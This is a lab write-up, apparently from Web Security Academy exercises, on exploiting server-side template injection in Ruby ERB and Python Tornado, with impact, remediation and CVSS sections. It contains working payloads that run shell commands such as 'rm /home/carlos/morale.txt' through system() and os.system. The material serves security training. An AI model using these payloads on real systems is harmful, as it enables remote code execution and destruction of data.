# SSTI

## 7. Basic server-side template injection

#### **Description**

The application is vulnerable to Server-Side Template Injection (SSTI) in the `message` parameter of the home page. When a product is out of stock, the application passes the value of the `message` URL parameter directly into a Ruby ERB (Embedded Ruby) template and renders it on the page without sanitization.

ERB is a templating engine that processes special syntax tags, specifically `<%= expression %>`, to evaluate Ruby expressions and embed their output in the rendered HTML. Because user input is being inserted into the template before it is evaluated (rather than after), an attacker can inject ERB syntax tags containing arbitrary Ruby code, which the server will execute server-side during the render cycle.

This is confirmed by injecting a mathematical expression and observing that the evaluated result, not the raw expression, appears on the page.

#### **Steps to Exploit**

1. Navigate to the application's home page and attempt to view details of an out-of-stock product. Observe that the URL contains a `message` parameter, e.g.:
/?message=Unfortunately+this+product+is+out+of+stock

1. Replace the `message` value with an ERB test payload to confirm template injection:
<%= 7*7 %>

1. URL-encode the payload and load the following URL in the browser:
https://YOUR-LAB-ID.web-security-academy.net/?message=<%25%3d+7*7+%25>

1. Observe that the page renders `49` in place of the message — confirming the server is evaluating the ERB expression, not displaying it as plain text.
1. From the Ruby documentation, identify the `system()` method, which executes OS-level shell commands.
1. Construct the final payload to delete the target file:
<%= system("rm /home/carlos/morale.txt") %>

1. URL-encode the payload and load the following URL:
https://YOUR-LAB-ID.web-security-academy.net/?message=<%25+system("rm+/home/carlos/morale.txt")+%25>

1. Observe that the server executes the command and the lab is marked as solved, confirming the file was deleted.
**Proof of Concept**

**URL:**

[https://YOUR-LAB-ID.web-security-academy.net/?message=](https://your-lab-id.web-security-academy.net/?message=)<%25+system("rm+/home/carlos/morale.txt")+%25>**Result:** Server executes `rm /home/carlos/morale.txt` as an OS command, deleting the target file.**How the injection works:**

- The `message` parameter value is inserted directly into an ERB template string on the server before rendering.
- ERB processes `<%= ... %>` as a Ruby code block and substitutes it with the evaluated result.
- The `system()` Ruby method passes its argument to the OS shell for execution.
- Because the expression is evaluated in the server's Ruby runtime, the command runs with the same privileges as the web application process.
![Screenshot](media/image28.png)

![Screenshot](media/image13.png)

#### **Impact**

- Full remote code execution on the server within the context of the application process.
- Ability to read, write, or delete arbitrary files accessible to the application user — demonstrated here by deleting `/home/carlos/morale.txt`.
- The vulnerability is exploitable via a plain GET request with no authentication required, making it trivially accessible to any external attacker.
#### **Mitigation / Remediation**

- Never pass user-controlled input directly into a template string that is subsequently evaluated. User data should be passed as a variable into a pre-compiled template, not concatenated into the template source.
- Validate and sanitize the `message` parameter server-side — if it is meant to display a fixed set of stock messages, use a server-side allowlist and map keys to strings instead of passing raw values through.
- Regularly audit any code paths where request parameters are interpolated into template strings, query strings, or command arguments.
#### **CVSS Score**

**CVSS v3.1 Score: 9.8 (Critical)** Vector: [`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)

#### **CVSS Justification**

- **Attack Vector — Network:** Exploitable remotely by crafting a URL; no special network positioning required.
- **Attack Complexity — Low:** No race conditions, prerequisite access, or advanced knowledge needed beyond basic ERB syntax.
- **Privileges Required — None:** The vulnerable endpoint is unauthenticated and publicly accessible.
- **User Interaction — None:** The attack is fully attacker-driven; no victim needs to click anything.
- **Scope — Unchanged:** The impact remains within the server environment the application runs in.
- **Confidentiality Impact — High:** Arbitrary file reads and command output retrieval are possible.
- **Integrity Impact — High:** Arbitrary file writes and deletions are possible, as demonstrated.
- **Availability Impact — High:** An attacker could delete critical files or disrupt the running application.
## 8. Basic Server-side template injection (code context)

#### **Description**

The application is vulnerable to Server-Side Template Injection (SSTI) in the `blog-post-author-display` preference setting on the account page. The application uses Python's Tornado templating engine to render the author name above blog post comments. Rather than inserting the user's chosen display name as a plain string value, the application embeds the raw parameter value directly into a Tornado template expression that is subsequently evaluated server-side.

#### **Steps to Exploit**

1. Log in using the credentials `wiener:peter` and post a comment on any blog post.
1. Navigate to the "My account" page and observe the display name preference selector (Full name / First name / Nickname). Submit any choice and intercept the request in Burp Proxy.
1. In Burp Proxy → HTTP history, locate the `POST /my-account/change-blog-post-author-display` request and send it to Burp Repeater.
1. In Repeater, modify the `blog-post-author-display` parameter to the following confirmation payload:
blog-post-author-display=user.name}}{{7*7}}

1. Send the request, then reload the blog post page containing your comment. Observe that the author name now renders as `Peter Wiener49}}`, confirming the server evaluated `7*7` as a Tornado expression, proving SSTI in code context.
1. From the Tornado documentation, identify that `{% ... %}` is used for Python statement blocks, including imports.
1. Construct the final payload that imports the `os` module and calls `system()` to delete the target file:
blog-post-author-display=user.name}}{%25+import+os+%25}{{os.system('rm%20/home/carlos/morale.txt')

1. Send the modified request in Repeater.
1. Reload the blog post page to trigger the template render and execute the injected Python code.
1. Observe that the lab is marked as solved, confirming `morale.txt` was deleted successfully.
#### **Proof of Concept**

**Confirmation Payload:**

blog-post-author-display=user.name}}{{7*7}}

**Confirmation Result:** Author name renders as `Peter Wiener49}}` — `7*7` was evaluated server-side by the Tornado engine.

**Exploitation Payload (URL-encoded):**

blog-post-author-display=user.name}}{%25+import+os+%25}{{os.system('rm%20/home/carlos/morale.txt')

**Decoded payload for clarity:**

user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')

![Screenshot](media/image22.png)

![Screenshot](media/image39.png)

#### **Impact**

- Full remote code execution on the server in the context of the web application process, triggered simply by loading a blog post page.
- Ability to read, modify, or delete arbitrary files accessible to the application user, demonstrated here by deleting `/home/carlos/morale.txt`.
- The stored nature of this injection (preference is saved, payload executes on every page render) means the attack persists until the preference is changed, repeatedly executing on each page load.
- Any other authenticated user or admin who loads the affected blog post would also trigger the injected payload, broadening the attack surface.
#### **Mitigation / Remediation**

- Never insert user-controlled input into the template source string before evaluation. Pass user data as a variable into a pre-compiled template , the template engine should receive data, not code fragments supplied by the user.
- The display name preference should be validated server-side against a strict allowlist of accepted values (`user.name`, `user.first_name`, `user.nickname`) and resolved to the corresponding object attribute in application code, not embedded raw into a template expression..
- Regularly audit all points where request parameters influence template construction, particularly in templating engines that support arbitrary code execution blocks such as Tornado, Jinja2, and ERB.
#### **CVSS Score**

**CVSS v3.1 Score: 8.8 (High)** Vector: [`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H)

#### **CVSS Justification**

- **Attack Vector — Network:** Exploitable remotely via authenticated HTTP requests with no special network positioning required.
- **Attack Complexity — Low:** The injection mechanism is straightforward once the code context is identified; no race conditions or special configurations needed.
- **Privileges Required — Low:** The attacker must be authenticated as a regular user (credentials `wiener:peter` used here), so some level of access is a prerequisite. Scored Low rather than None because authentication is required.
- **User Interaction — None:** The payload executes automatically when the blog post page is loaded, requiring no action from a victim other than normal browsing.
- **Scope — Unchanged:** Impact remains within the server environment the application process operates in.
- **Confidentiality Impact — High:** Arbitrary command execution enables reading of sensitive files and environment data.
- **Integrity Impact — High:** Arbitrary file writes and deletions are possible, as demonstrated.
- **Availability Impact — High:** The stored payload executes on every page render; an attacker could use this to persistently disrupt application resources.
